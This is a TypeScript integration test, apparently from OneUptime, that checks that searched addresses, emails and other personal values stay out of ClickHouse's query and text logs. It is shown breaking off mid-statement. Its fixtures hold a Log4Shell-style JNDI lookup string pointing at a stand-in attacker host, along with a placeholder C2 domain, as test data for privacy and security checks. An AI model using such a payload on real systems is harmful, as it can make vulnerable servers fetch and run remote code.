import Log from "Common/Models/AnalyticsModels/Log";
import Metric from "Common/Models/AnalyticsModels/Metric";
import NetworkFlow from "Common/Models/AnalyticsModels/NetworkFlow";
import SecurityEvent from "Common/Models/AnalyticsModels/SecurityEvent";
import Span from "Common/Models/AnalyticsModels/Span";
import ThreatIntelIndicator from "Common/Models/AnalyticsModels/ThreatIntelIndicator";
import { ClickHouseClientConfigOptions } from "Common/Server/Infrastructure/ClickhouseConfig";
import ClickhouseDatabase, {
  ClickhouseClient,
} from "Common/Server/Infrastructure/ClickhouseDatabase";
import { Results } from "Common/Server/Services/AnalyticsDatabaseService";
import NetworkTrafficAggregationService from "Common/Server/Services/NetworkTrafficAggregationService";
import ThreatIntelIndicatorService from "Common/Server/Services/ThreatIntelIndicatorService";
import { appendAttributeFilters } from "Common/Server/Utils/AnalyticsDatabase/AttributeFilterStatement";
import { getClickhouseDatabaseName } from "Common/Server/Utils/AnalyticsDatabase/ClusterConfig";
import {
  SQL,
  Statement,
} from "Common/Server/Utils/AnalyticsDatabase/Statement";
import StatementGenerator from "Common/Server/Utils/AnalyticsDatabase/StatementGenerator";
import {
  TelemetrySampleCaps,
  buildTelemetryMetricSampleStatement,
} from "Common/Server/Utils/DataSecurity/Telemetry/TelemetryDataScanner";
import {
  OccurrencePlan,
  buildTelemetryOccurrenceStatement,
  planOccurrenceRead,
} from "Common/Server/Utils/DataSecurity/Telemetry/TelemetryFindingOccurrences";
import { DataStoreKind } from "Common/Types/DataSecurity/DataStoreKind";
import {
  buildSignedInRequestsStatement,
  buildSignedInSignInsStatement,
  getSecuritySignedInMatchOfAddresses,
} from "Common/Server/Utils/SecurityAutomaticResponse/SecuritySignedInAddresses";
import { buildAddressAsnsStatement } from "Common/Server/Utils/SecurityAutomaticResponse/SecurityRepeatOffenderNetworks";
import {
  buildEdgeActivityStatement,
  buildReachedRequestsStatement,
} from "Common/Server/Utils/SecurityCase/Context/SecurityCaseImpact";
import { buildSignedInUsersStatement } from "Common/Server/Utils/SecurityCase/StepChecks/Evidence/AddressFacts";
import {
  buildLogRequestsStatement,
  buildRequestBucketsStatement,
  buildSpanRequestsStatement,
} from "Common/Server/Utils/SecurityCase/StepChecks/Evidence/AddressRequests";
import { AddressRequestsSource } from "Common/Server/Utils/SecurityCase/StepChecks/Evidence/AddressRequestBuckets";
import {
  SecurityTelemetryTable,
  buildSecurityTelemetryMentionsStatement,
} from "Common/Server/Utils/SecurityEvent/Connections/SecurityTelemetryStatements";
import { buildTextMatchesValue } from "Common/Server/Utils/SecurityEvent/SecurityValueMatch";
import { buildFlowsOfAddressesStatement } from "Common/Server/Utils/SecurityEvent/TelemetryScan/TelemetryScanStatements";
import { buildWatchlistTextMatch } from "Common/Server/Utils/SecurityEvent/Watchlists/SecurityWatchlistMatch";
import HashedAddressSearch, {
  HashedAddressTokens,
} from "Common/Server/Utils/Telemetry/HashedAddressSearch";
import ScrubHashToken from "Common/Server/Utils/Telemetry/ScrubHashToken";
import TableColumnType from "Common/Types/AnalyticsDatabase/TableColumnType";
import Includes from "Common/Types/BaseDatabase/Includes";
import Search from "Common/Types/BaseDatabase/Search";
import OneUptimeDate from "Common/Types/Date";
import { JSONObject } from "Common/Types/JSON";
import ObjectID from "Common/Types/ObjectID";
import { SecurityEntityType } from "Common/Types/SecurityCase/SecurityEntity";
import { HashedAddressSignal } from "Common/Types/Telemetry/HashedAddressSearch";
import { holdsSecurityScanWord } from "Common/Utils/SecurityEvent/SecurityScanWords";
import { getTelemetrySearchValues } from "Common/Utils/SecurityCase/SecurityTelemetrySearch";
import {
  readByIndexTexts,
  statementAsSentBefore,
} from "Common/Tests/Helpers/StatementEcho";
import {
  afterAll,
  beforeAll,
  describe,
  expect,
  jest,
  test,
} from "@jest/globals";

/*
 * ------------------------------------------------------------------
 * NO PERSONAL OR SENSITIVE VALUE REACHES CLICKHOUSE'S OWN RECORDS
 * (#11622, #11623), against a real ClickHouse server.
 *
 * ClickHouse writes every query down: in system.query_log with its
 * parameters filled in (at any log level), in its Error line when it fails,
 * at Debug and Trace in the lines about the plan it makes - and a
 * Distributed table sends each shard its own query, which that shard writes
 * down in turn, every constant the initiator folded spelled as its text. So
 * an address a person searched for, beside the project's keyed token for it
 * (the mapping the address vault keeps), a case's emails and addresses, an
 * event's observables, the addresses a network's flows are read for, a
 * metric named after a user, a project's own detector pattern and a
 * watchlist's entries all stayed in ClickHouse's records - 6 hours on
 * OneUptime's own server, 30 days under the Altinity operator, forever on
 * a stock one.
 *
 * Each read below is built by the code that sends it, and run beside the
 * same read as it was sent before (statementAsSentBefore): both must read
 * the same rows. Then each is run twice (so the query condition cache is
 * warm), once failing (for the Error line), and through a shard - the
 * remote() table function, which sends the server a query of its own as a
 * Distributed table sends each shard - and everything ClickHouse wrote
 * down about it is read back: query_log, the shard's query_log, and every
 * text_log line of either, Trace and Debug among them. The read as sent now
 * leaves none of its values there; the read as it was sent before did.
 *
 * Opt in by pointing TEST_CLICKHOUSE_URL at a disposable server - the image
 * as it ships, which keeps its Trace lines in system.text_log:
 *
 *   docker run -d --rm -p 18125:8123 -e CLICKHOUSE_PASSWORD=test \
 *     clickhouse/clickhouse-server:26.7
 *   TEST_CLICKHOUSE_URL=http://default:test@localhost:18125 \
 *     npx jest Tests/Telemetry/PersonalValuesClickhouse.test.ts
 *
 * Run it against the oldest version OneUptime supports too:
 * clickhouse/clickhouse-server:24.8 (and 25.8, 26.3), as the
 * clickhouse-versions job does. PERSONAL_VALUES_REPORT=1 prints, for each
 * read, the records the read as sent before wrote its values in.
 * ------------------------------------------------------------------
 */

jest.mock("Common/Server/Utils/Logger", () => {
  return {
    __esModule: true,
    default: {
      debug: jest.fn(),
      info: jest.fn(),
      warn: jest.fn(),
      error: jest.fn(),
    },
  };
});

const endpoint: string | undefined = process.env["TEST_CLICKHOUSE_URL"];

jest.setTimeout(180000);

const integration: typeof describe.skip = endpoint ? describe : describe.skip;

const database: string = `personal_values_test_${process.pid}_${Date.now()}`;

const PROJECT: ObjectID = new ObjectID("11623000-0000-4000-8000-00000000000a");
const SERVICE: string = "11623000-0000-4000-8000-00000000000c";

// The values the reads compare: a person's address, its keyed token, an email, a metric named after a user.
const ADDRESS: string = "203.0.113.7";
const TOKEN: string = ScrubHashToken.ofIpAddress({
  projectId: PROJECT,
  address: ADDRESS,
});
const EMAIL: string = "alice@example.org";
const EMAIL_METRIC: string = `signups.${EMAIL}.count`;
const DOMAIN: string = "evil-c2.example";
const RANGE: string = "203.0.113.0/24";
// A scan's word (#11622): the cloud metadata address.
const METADATA_ADDRESS: string = "169.254.169.254";
const LOOKUP: string = "${jndi:ldap://attacker.example/a}";
// A project's own data type's pattern, written for RE2: it spells a customer's address.
const OWN_PATTERN: string = "alice@example\\.org";

const CAPS: TelemetrySampleCaps = {
  textLength: 8192,
  attributeValueLength: 4096,
  attributesPerRecord: 128,
  eventsPerSpan: 16,
  attributesPerEvent: 32,
};

const NOW: Date = new Date();
const SINCE: Date = new Date(NOW.getTime() - 24 * 60 * 60 * 1000);
const UNTIL: Date = new Date(NOW.getTime() + 60 * 60 * 1000);

const TABLES: Record<string, string> = {
  log: new Log().tableName,
  span: new Span().tableName,
  event: new SecurityEvent().tableName,
  indicator: new ThreatIntelIndicator().tableName,
  metric: new Metric().tableName,
  flow: new NetworkFlow().tableName,
};

// One line or row of what ClickHouse wrote down about a query.
interface ServerRecord {
  source: string;
  level: string;
  text: string;
}

interface Read {
  name: string;
  issue: string;
  statement: () => Statement | Promise<Statement>;
  // What none of ClickHouse's records may hold.
  values: Array<string>;
  // Whether the read finds a row in the fixtures: its rows then prove the same read.
  findsRows: boolean;
  /*
   * A scan's words, which Statement sent hex encoded before too (#6419):
   * folded, they were written down only where ClickHouse folds and prints
   * - the plan lines and a shard's query, under the analyzer every version
   * runs by default (on 26.7, the older analyzer sends a shard the hex and
   * prints no plan line). So the control is held to that analyzer.
   */
  scanWords?: boolean;
}

integration(
  "Personal values against ClickHouse: kept out of its records",
  () => {
    let clickhouse: ClickhouseDatabase;
    let client: ClickhouseClient;
    let username: string = "default";
    let password: string = "";
    let textLogPresent: boolean = false;
    let originalThreatIntel: Partial<typeof ThreatIntelIndicatorService> = {};
    let runs: number = 0;

    // Every table the reads name, as the test's database holds it.
    function inTestDatabase(query: string): string {
      return query
        .split(`${getClickhouseDatabaseName()}.`)
        .join(`${database}.`);
    }

    /*
     * The same query, read through a shard: each table as remote() of this
     * server, as a Distributed table sends it - a table named in the text,
     * or bound as an identifier ({p3:Identifier}).
     */
    function throughShard(
      query: string,
      queryParams: Record<string, unknown>,
    ): string {
      let shardQuery: string = inTestDatabase(query);

      for (const table of Object.values(TABLES)) {
        const remote: string = `remote('localhost:9000', ${database}, ${table}, '${username}', '${password}')`;

        shardQuery = shardQuery
          .split(`FROM ${database}.${table}`)
          .join(`FROM ${remote}`)
          .split(`FROM ${table}`)
          .join(`FROM ${remote}`);

        for (const [name, value] of Object.entries(queryParams)) {
          if (value === table) {
            shardQuery = shardQuery
              .split(`FROM {${name}:Identifier}`)
              .join(`FROM ${remote}`);
          }
        }
      }

      return shardQuery;
    }

    async function rowsOf(
      query: string,
      queryParams: Record<string, unknown>,
      settings: JSONObject = {},
      queryId?: string,
    ): Promise<Array<JSONObject>> {
      const result: { json: () => Promise<unknown> } = await client.query({
        query,
        query_params: queryParams,
        format: "JSONEachRow",
        clickhouse_settings: settings as never,
        ...(queryId ? { query_id: queryId } : {}),
      });

      return (await result.json()) as Array<JSONObject>;
    }

    function sorted(rows: Array<JSONObject>): Array<string> {
      return rows
        .map((row: JSONObject): string => {
          return JSON.stringify(row);
        })
        .sort();
    }

    /*
     * Runs a statement as OneUptime runs it - twice, then once failing - and
     * as a shard is sent it, once and failing: the query ids ClickHouse wrote
     * each under.
     */
    async function runEveryWay(
      statement: Statement,
      settings: JSONObject,
    ): Promise<Array<string>> {
      const stamp: string = `pv-${process.pid}-${Date.now()}-${runs++}`;
      const ids: Array<string> = [];
      const failing: JSONObject = {
        ...settings,
        max_rows_to_read: 1,
        read_overflow_mode: "throw",
      };

      for (const attempt of [0, 1]) {
        const id: string = `${stamp}-ok-${attempt}`;

        await rowsOf(
          inTestDatabase(statement.query),
          statement.query_params,
          settings,
          id,
        );
        ids.push(id);
      }

      const failed: string = `${stamp}-failed`;

      await rowsOf(
        inTestDatabase(statement.query),
        statement.query_params,
        failing,
        failed,
      ).catch((): void => {});
      ids.push(failed);

      for (const [suffix, shardSettings] of [
        ["shard", { ...settings, prefer_localhost_replica: 0 }],
        ["shard-failed", { ...failing, prefer_localhost_replica: 0 }],
      ] as Array<[string, JSONObject]>) {
        const id: string = `${stamp}-${suffix}`;

        await rowsOf(
          throughShard(statement.query, statement.query_params),
          statement.query_params,
          shardSettings,
          id,
        ).catch((): void => {});
        ids.push(id);
      }

      return ids;
    }

    /*
     * What ClickHouse wrote down about the queries: query_log, the queries a
     * shard was sent (initial_query_id), and when the server keeps it, every
     * text_log line of any of them or naming one.
     */
    async function serverRecordsOf(
      queryIds: Array<string>,
    ): Promise<Array<ServerRecord>> {
      await client.command({ query: "SYSTEM FLUSH LOGS" });

      const records: Array<ServerRecord> = [];
      const queryLog: Array<JSONObject> = await rowsOf(
        "SELECT toString(type) AS type, query_id AS id, is_initial_query AS initial, query, exception FROM system.query_log WHERE has({ids:Array(String)}, query_id) OR has({ids:Array(String)}, initial_query_id)",
        { ids: queryIds },
      );
      const allIds: Set<string> = new Set<string>(queryIds);

      for (const row of queryLog) {
        allIds.add(String(row["id"]));
        const where: string =
          Number(row["initial"]) === 1 ? "query_log" : "a shard's query_log";

        records.push(
          {
            source: `${where}.query`,
            level: String(row["type"]),
            text: String(row["query"]),
          },
          {
            source: `${where}.exception`,
            level: String(row["type"]),
            text: String(row["exception"]),
          },
        );
      }

      if (textLogPresent) {
        const textLog: Array<JSONObject> = await rowsOf(
          "SELECT toString(level) AS level, logger_name, message FROM system.text_log WHERE has({ids:Array(String)}, query_id) OR multiSearchAny(message, {ids:Array(String)})",
          { ids: [...allIds] },
        );

        for (const row of textLog) {
          records.push({
            source: `text_log ${String(row["logger_name"])}`,
            level: String(row["level"]),
            text: String(row["message"]),
          });
        }
      }

      return records;
    }

    // The records that hold any of the values, as written - but those `exempt` says a server writes by design.
    function holding(
      records: Array<ServerRecord>,
      values: Array<string>,
      exempt: (
        record: ServerRecord,
        value: string,
      ) => boolean = (): boolean => {
        return false;
      },
    ): Array<string> {
      const found: Set<string> = new Set<string>();

      for (const record of records) {
        for (const value of values) {
          if (record.text.includes(value) && !exempt(record, value)) {
            found.add(`${record.source} <${record.level}>: ${value}`);
          }
        }
      }

      return [...found].sort();
    }

    /*
     * The one record a statement kept out of the plan may still be in: the
     * older analyzer - which a server can still be set to run, and OneUptime
     * never sets - inlines a scalar subquery's result as a literal, and
     * 24.8's PREWHERE optimizer prints it at Trace. So under it, that line
     * alone may hold a value the statement reads by an index (readByIndex);
     * every other record, and every other value, stays clean. 25.8 and later
     * print no such line.
     */
    function writtenByTheOlderAnalyzer(
      statement: Statement,
      settings: JSONObject,
    ): (record: ServerRecord, value: string) => boolean {
      const readByIndex: Array<string> =
        settings["enable_analyzer"] === 0 ? readByIndexTexts(statement) : [];

      return (record: ServerRecord, value: string): boolean => {
        return (
          record.source === "text_log QueryPlanOptimizePrewhere" &&
          record.level === "Trace" &&
          readByIndex.some((text: string): boolean => {
            return text.includes(value);
          })
        );
      };
    }

    async function examine(read: Read, settings: JSONObject): Promise<void> {
      const now: Statement = await read.statement();
      const before: Statement = statementAsSentBefore(
        now,
        holdsSecurityScanWord,
      );

      // The same rows as before.
      const rowsNow: Array<JSONObject> = await rowsOf(
        inTestDatabase(now.query),
        now.query_params,
        settings,
      );
      const rowsBefore: Array<JSONObject> = await rowsOf(
        inTestDatabase(before.query),
        before.query_params,
        settings,
      );

      expect({ read: read.name, rows: sorted(rowsNow) }).toEqual({
        read: read.name,
        rows: sorted(rowsBefore),
      });

      if (read.findsRows) {
        expect({ read: read.name, found: rowsNow.length > 0 }).toEqual({
          read: read.name,
          found: true,
        });
      }

      // Nothing of it written down, now.
      const recordsNow: Array<ServerRecord> = await serverRecordsOf(
        await runEveryWay(now, settings),
      );

      expect(recordsNow.length).toBeGreaterThan(0);
      expect({
        read: read.name,
        holding: holding(
          recordsNow,
          read.values,
          writtenByTheOlderAnalyzer(now, settings),
        ),
      }).toEqual({ read: read.name, holding: [] });

      // The control: as it was sent before, the same read wrote them down.
      if (read.scanWords && settings["enable_analyzer"] === 0) {
        return;
      }

      const recordsBefore: Array<ServerRecord> = await serverRecordsOf(
        await runEveryWay(before, settings),
      );
      const heldBefore: Array<string> = holding(recordsBefore, read.values);

      // PERSONAL_VALUES_REPORT=1: where the read as sent before wrote its values down.
      if (process.env["PERSONAL_VALUES_REPORT"]) {
        process.stdout.write(
          `${JSON.stringify({
            read: read.name,
            analyzer: settings["enable_analyzer"],
            before: [
              ...new Set(
                heldBefore.map((record: string): string => {
                  return record.split(":")[0]!;
                }),
              ),
            ],
          })}\n`,
        );
      }

      expect({
        read: read.name,
        before: heldBefore.length > 0,
      }).toEqual({ read: read.name, before: true });
    }

    beforeAll(async (): Promise<void> => {
      const url: URL = new URL(endpoint!);

      if (!["localhost", "127.0.0.1", "[::1]"].includes(url.hostname)) {
        throw new Error(
          "TEST_CLICKHOUSE_URL must point at a local, disposable ClickHouse server.",
        );
      }

      username = decodeURIComponent(url.username) || "default";
      password = decodeURIComponent(url.password);

      const options: ClickHouseClientConfigOptions = {
        url: `${url.protocol}//${url.host}`,
        username,
        password,
        database,
        request_timeout: 60000,
      };

      clickhouse = new ClickhouseDatabase(options);
      client = await clickhouse.connect(options);

      for (const model of [
        new Log(),
        new Span(),
        new SecurityEvent(),
        new ThreatIntelIndicator(),
        new Metric(),
        new NetworkFlow(),
      ]) {
        const columns: Statement = new StatementGenerator<typeof model>({
          modelType: model.constructor as never,
          database: clickhouse,
        }).toColumnsCreateStatement(model.tableColumns);

        await client.command({
          query: `CREATE TABLE ${database}.${model.tableName} (${columns.query}) ENGINE = MergeTree PARTITION BY (${model.partitionKey}) PRIMARY KEY (${model.primaryKeys.join(", ")}) ORDER BY (${model.sortKeys.join(", ")})`,
          query_params: columns.query_params,
        });
      }

      const at: (minutesAgo: number) => string = (
        minutesAgo: number,
      ): string => {
        return OneUptimeDate.toClickhouseDateTime(
          new Date(NOW.getTime() - minutesAgo * 60 * 1000),
        );
      };
      const retention: string = OneUptimeDate.toClickhouseDateTime(
        OneUptimeDate.addRemoveDays(NOW, 30),
      );
      const common: (minutesAgo: number) => JSONObject = (
        minutesAgo: number,
      ): JSONObject => {
        return {
          projectId: PROJECT.toString(),
          primaryEntityId: SERVICE,
          // A service's records, as Data Security's reads take them (ServiceType.OpenTelemetry).
          primaryEntityType: "OpenTelemetry",
          retentionDate: retention,
          createdAt: at(minutesAgo),
        };
      };

      // Log lines: the address as written and as its token, an email, a lookup, and lines that hold none.
      const logRows: Array<JSONObject> = [
        [ADDRESS, `Failed password for admin from ${ADDRESS} port 22`],
        [TOKEN, `Failed password for admin from ${TOKEN} port 22`],
        ["198.51.100.20", `sent the receipt to ${EMAIL}`],
        ["198.51.100.21", `GET /?x=${LOOKUP} 404`],
        ["198.51.100.22", "GET /items?page=2 200"],
      ].map(([address, body]: Array<string>, index: number): JSONObject => {
        return {
          ...common(index + 1),
          _id: `log-${index}`,
          time: at(index + 1),
          timeUnixNano: `${NOW.getTime() - (index + 1) * 60 * 1000}000000`,
          severityText: "Information",
          severityNumber: 9,
          attributes: {
            "client.address": address,
            "user.email": index === 2 ? EMAIL : "bob@example.com",
          },
          attributeKeys: ["client.address", "user.email"],
          body,
        };
      });

      await client.insert({
        table: `${database}.${TABLES["log"]!}`,
        values: logRows,
        format: "JSONEachRow",
      });

      // Server spans from the address and from its token, a user signed in on one.
      await client.insert({
        table: `${database}.${TABLES["span"]!}`,
        values: [ADDRESS, TOKEN, "198.51.100.30"].map(
          (address: string, index: number): JSONObject => {
            return {
              ...common(index + 1),
              startTime: at(index + 1),
              endTime: at(index + 1),
              startTimeUnixNano: `${NOW.getTime() - (index + 1) * 60 * 1000}000000`,
              endTimeUnixNano: `${NOW.getTime() - (index + 1) * 60 * 1000}000000`,
              durationUnixNano: "1000000",
              traceId: `a${index}`.padEnd(32, "0"),
              spanId: `b${index}`.padEnd(16, "0"),
              parentSpanId: "",
              name: `GET from ${address}`,
              kind: "SPAN_KIND_SERVER",
              attributes: {
                "client.address": address,
                "enduser.id": index === 0 ? "alice" : "",
                "user.email": index === 0 ? EMAIL : "",
              },
              attributeKeys: ["client.address", "enduser.id", "user.email"],
            };
          },
        ),
        format: "JSONEachRow",
      });

      // Security events: a sign-in and a request from the address, one from the metadata address.
      await client.insert({
        table: `${database}.${TABLES["event"]!}`,
        values: [
          [
            ADDRESS,
            "alice",
            3002,
            "Success",
            `sign-in of alice from ${ADDRESS}`,
          ],
          [ADDRESS, "", 4002, "Failure", `GET /login from ${ADDRESS}`],
          [
            METADATA_ADDRESS,
            "",
            4002,
            "Failure",
            `GET from ${METADATA_ADDRESS}`,
          ],
          ["198.51.100.40", "bob", 3002, "Success", "sign-in of bob"],
        ].map((event: Array<string | number>, index: number): JSONObject => {
          const [ip, user, classUid, status, message] = event as [
            string,
            string,
            number,
            string,
            string,
          ];

          return {
            ...common(index + 1),
            time: at(index + 1),
            eventUid: `event-${index}`,
            categoryUid: 3,
            categoryName: "Identity & Access Management",
            classUid,
            className: classUid === 3002 ? "Authentication" : "HTTP Activity",
            activityName: "Logon",
            severityId: 3,
            severityName: "Medium",
            statusName: status,
            message,
            vendorName: "Fixture",
            productName: "Fixture",
            principalUser: user,
            principalIp: ip,
            targetResource: "/login",
            observables: [ip, user ? `${user}@example.org` : "", DOMAIN].filter(
              (value: string): boolean => {
                return value.length > 0;
              },
            ),
            attributes: { "src.ip": ip },
            attributeKeys: ["src.ip"],
            requestOutcome: "Reached App",
          };
        }),
        format: "JSONEachRow",
      });

      // Threat intel indicators: the address and a domain are on a feed.
      await client.insert({
        table: `${database}.${TABLES["indicator"]!}`,
        values: [ADDRESS, DOMAIN, "192.0.2.99"].map(
          (value: string, index: number): JSONObject => {
            return {
              projectId: PROJECT.toString(),
              feedId: "11623000-0000-4000-8000-0000000000f1",
              feedName: "Fixture feed",
              stixId: `indicator--11623000-0000-4000-8000-00000000010${index}`,
              indicatorType: value === DOMAIN ? "domain-name" : "ipv4-addr",
              indicatorValue: value,
              indicatorName: "",
              confidence: 80,
              stixLabels: [],
              validFrom: OneUptimeDate.toClickhouseDateTime64(SINCE),
              validUntil: OneUptimeDate.toClickhouseDateTime64(
                OneUptimeDate.addRemoveDays(NOW, 30),
              ),
              revoked: false,
              version: 1,
              retentionDate: retention,
              _id: `indicator-${index}`,
              createdAt: at(1),
            };
          },
        ),
        format: "JSONEachRow",
      });

      // A metric named after a user, and one that is a key.
      await client.insert({
        table: `${database}.${TABLES["metric"]!}`,
        values: [EMAIL_METRIC, "http.server.duration"].map(
          (name: string, index: number): JSONObject => {
            return {
              ...common(1),
              name,
              metricPointType: "Sum",
              time: at(1),
              timeUnixNano: `${NOW.getTime() - 60 * 1000}000000`,
              attributes: { "host.name": "web-1" },
              attributeKeys: ["host.name"],
              value: index + 1,
              _id: `metric-${index}`,
            };
          },
        ),
        format: "JSONEachRow",
      });

      // Network flows: a host's traffic with the address, both ways, and traffic of another.
      await client.insert({
        table: `${database}.${TABLES["flow"]!}`,
        values: [
          ["10.0.0.5", ADDRESS, 443],
          [ADDRESS, "10.0.0.5", 22],
          ["10.0.0.6", "198.51.100.50", 443],
        ].map((flow: Array<string | number>, index: number): JSONObject => {
          const [srcIp, dstIp, dstPort] = flow as [string, string, number];

          return {
            projectId: PROJECT.toString(),
            networkDeviceId: SERVICE,
            exporterIp: "10.0.0.1",
            srcIp,
            dstIp,
            srcPort: 40000 + index,
            dstPort,
            protocol: 6,
            octets: 2048,
            packets: 10,
            flowStartAt: at(index + 1),
            flowEndAt: at(index + 1),
            ingestedAt: at(index + 1),
            flowFormat: "IPFIX",
            samplingRate: 1,
            flowCount: 1,
            srcName: "",
            dstName: "",
            _id: `flow-${index}`,
            createdAt: at(index + 1),
          };
        }),
        format: "JSONEachRow",
      });

      originalThreatIntel = {
        database: ThreatIntelIndicatorService.database,
        databaseClient: ThreatIntelIndicatorService.databaseClient,
      } as Partial<typeof ThreatIntelIndicatorService>;
      ThreatIntelIndicatorService.database = clickhouse;
      ThreatIntelIndicatorService.databaseClient = client;

      const textLog: Array<JSONObject> = await rowsOf(
        "SELECT count() AS present FROM system.tables WHERE database = 'system' AND name = 'text_log'",
        {},
      );
      textLogPresent = Number(textLog[0]?.["present"]) > 0;
    });

    afterAll(async (): Promise<void> => {
      Object.assign(ThreatIntelIndicatorService, originalThreatIntel);

      if (client) {
        await client.command({ query: `DROP DATABASE IF EXISTS ${database}` });
      }

      if (clickhouse) {
        await clickhouse.disconnect();
      }
    });

    const tokens: HashedAddressTokens = new HashedAddressTokens(PROJECT);

    function logRead(where: Statement): Statement {
      const statement: Statement = new Statement();

      statement.append(
        `SELECT _id FROM ${database}.${TABLES["log"]!} WHERE TRUE `,
      );
      statement.append(where);

      return statement;
    }

    function logWhere(query: Record<string, unknown>): Statement {
      return new StatementGenerator<Log>({
        modelType: Log,
        database: clickhouse,
      }).toWhereStatement(query as never);
    }

    const READS: Array<Read> = [
      {
        name: "the address search: a log's body contains the address",
        issue: "#11623",
        statement: (): Statement => {
          return logRead(
            logWhere(
              HashedAddressSearch.bindQueryWith({
                query: { projectId: PROJECT, body: new Search(ADDRESS) },
                signal: HashedAddressSignal.Logs,
                tokens,
              }),
            ),
          );
        },
        values: [ADDRESS, TOKEN],
        findsRows: true,
      },
      {
        name: "the address search: a log's attribute equals the address",
        issue: "#11623",
        statement: (): Statement => {
          return logRead(
            logWhere(
              HashedAddressSearch.bindQueryWith({
                query: {
                  projectId: PROJECT,
                  attributes: { "client.address": ADDRESS },
                },
                signal: HashedAddressSignal.Logs,
                tokens,
              }),
            ),
          );
        },
        values: [ADDRESS, TOKEN],
        findsRows: true,
      },
      {
        name: "the address search in a chart: an attribute filter and free text",
        issue: "#11623",
        statement: (): Statement => {
          const statement: Statement = SQL`SELECT count() AS lines FROM `;

          statement.append(`${database}.${TABLES["log"]!}`);
          statement.append(
            SQL` WHERE projectId = ${{
              type: TableColumnType.ObjectID,
              value: PROJECT,
            }} AND `,
          );
          statement.append(
            HashedAddressSearch.containsCondition({
              column: "body",
              text: ADDRESS,
              tokens,
            }),
          );
          appendAttributeFilters({
            statement,
            attributes: HashedAddressSearch.bindSerializedAttributes(
              { "client.address": ADDRESS },
              tokens,
            ),
            validateKey: (): void => {},
          });

          return statement;
        },
        values: [ADDRESS, TOKEN],
        findsRows: true,
      },
      {
        name: "the address search in a trace chart: a list of span names",
        issue: "#11623",
        statement: (): Statement => {
          const statement: Statement = SQL`SELECT spanId FROM `;

          statement.append(`${database}.${TABLES["span"]!}`);
          statement.append(
            SQL` WHERE name IN (${HashedAddressSearch.listParameter(
              [`GET from ${ADDRESS}`],
              tokens,
            )})`,
          );

          return statement;
        },
        values: [ADDRESS, TOKEN],
        findsRows: true,
      },
      {
        name: "who signed in from an address: the app's requests",
        issue: "#11623",
        statement: (): Statement => {
          return buildSignedInRequestsStatement({
            projectId: PROJECT,
            match: getSecuritySignedInMatchOfAddresses({
              projectId: PROJECT,
              addresses: [ADDRESS],
              isHashing: true,
            }),
            since: SINCE,
            until: UNTIL,
            signal: "trace",
          });
        },
        values: [ADDRESS, TOKEN],
        findsRows: true,
      },
      {
        name: "who signed in from an address: the identity provider's sign-ins",
        issue: "#11623",
        statement: (): Statement => {
          return buildSignedInSignInsStatement({
            projectId: PROJECT,
            match: getSecuritySignedInMatchOfAddresses({
              projectId: PROJECT,
              addresses: [ADDRESS],
              isHashing: true,
            }),
            since: SINCE,
            until: UNTIL,
          });
        },
        values: [ADDRESS, TOKEN],
        findsRows: true,
      },
      {
        name: "a security case's values in your logs",
        issue: "#11623",
        statement: (): Statement => {
          return buildSecurityTelemetryMentionsStatement({
            table: SecurityTelemetryTable.Logs,
            databaseName: database,
            tableName: TABLES["log"]!,
            projectId: PROJECT,
            startTime: SINCE,
            endTime: UNTIL,
            values: getTelemetrySearchValues([
              { type: SecurityEntityType.IpAddress, value: ADDRESS },
              { type: SecurityEntityType.Other, value: EMAIL },
            ]).values,
            serviceFilter: {},
          })!;
        },
        values: [ADDRESS, EMAIL],
        findsRows: true,
      },
      {
        name: "a security case's values in your traces",
        issue: "#11623",
        statement: (): Statement => {
          return buildSecurityTelemetryMentionsStatement({
            table: SecurityTelemetryTable.Spans,
            databaseName: database,
            tableName: TABLES["span"]!,
            projectId: PROJECT,
            startTime: SINCE,
            endTime: UNTIL,
            values: getTelemetrySearchValues([
              { type: SecurityEntityType.IpAddress, value: ADDRESS },
              { type: SecurityEntityType.Other, value: EMAIL },
            ]).values,
            serviceFilter: {},
          })!;
        },
        values: [ADDRESS, EMAIL],
        findsRows: true,
      },
      {
        name: "threat intel: an event's observables looked up",
        issue: "#11623",
        statement: async (): Promise<Statement> => {
          let captured: Statement | null = null;
          const spy: ReturnType<typeof jest.spyOn> = jest
            .spyOn(ThreatIntelIndicatorService, "executeQuery")
            .mockImplementation((async (statement: Statement) => {
              if (!captured) {
                captured = statement;
              }
              return {
                json: (): Promise<unknown> => {
                  return Promise.resolve({ data: [] });
                },
              } as unknown as Results;
            }) as never);

          await ThreatIntelIndicatorService.findActiveIndicatorsByValues({
            projectId: PROJECT,
            values: [ADDRESS, DOMAIN, EMAIL],
            now: NOW,
          });
          spy.mockRestore();

          return captured!;
        },
        values: [ADDRESS, DOMAIN, EMAIL],
        findsRows: true,
      },
      {
        name: "Data Security: a metric named after a user",
        issue: "#11623",
        statement: (): Statement => {
          return buildTelemetryMetricSampleStatement({
            projectId: PROJECT,
            since: SINCE,
            until: UNTIL,
            metrics: [EMAIL_METRIC, "http.server.duration"].map(
              (metricName: string) => {
                return {
                  ownerId: SERVICE,
                  metricName,
                  points: 1,
                  newestMinute: SINCE,
                  newestMinutePoints: 1,
                };
              },
            ),
            perMetric: 10,
            caps: CAPS,
          });
        },
        values: [EMAIL_METRIC, EMAIL],
        findsRows: true,
      },
      {
        name: "Data Security: a project's own pattern, narrowing a search for a finding's records",
        issue: "#11623",
        statement: (): Statement => {
          const plan: OccurrencePlan = planOccurrenceRead(
            DataStoreKind.TelemetryLogs,
            "body",
          )!;

          return buildTelemetryOccurrenceStatement({
            projectId: PROJECT,
            since: SINCE,
            until: UNTIL,
            plan,
            ownerId: SERVICE,
            limit: 100,
            caps: CAPS,
            prefilter: OWN_PATTERN,
          });
        },
        // The customer's address the pattern spells (ClickHouse prints its backslash escaped).
        values: ["alice@example"],
        findsRows: true,
      },
      {
        name: "a watchlist of users and addresses, a range among them",
        issue: "#11622",
        statement: (): Statement => {
          const statement: Statement = SQL`SELECT eventUid FROM `;

          statement.append(`${database}.${TABLES["event"]!}`);
          statement.append(" WHERE ");
          statement.append(
            buildWatchlistTextMatch(new Statement(["principalIp"], []), {
              name: "watched",
              entityType: SecurityEntityType.IpAddress,
              exactValues: [ADDRESS, METADATA_ADDRESS],
              patterns: ["198.51.100.4*"],
              ranges: [RANGE],
            }),
          );

          return statement;
        },
        values: [ADDRESS, METADATA_ADDRESS, "198.51.100.4", RANGE],
        findsRows: true,
      },
      {
        name: "a rule exception's user",
        issue: "#11623",
        statement: (): Statement => {
          const statement: Statement = SQL`SELECT eventUid FROM `;

          statement.append(`${database}.${TABLES["event"]!}`);
          statement.append(" WHERE ");
          statement.append(
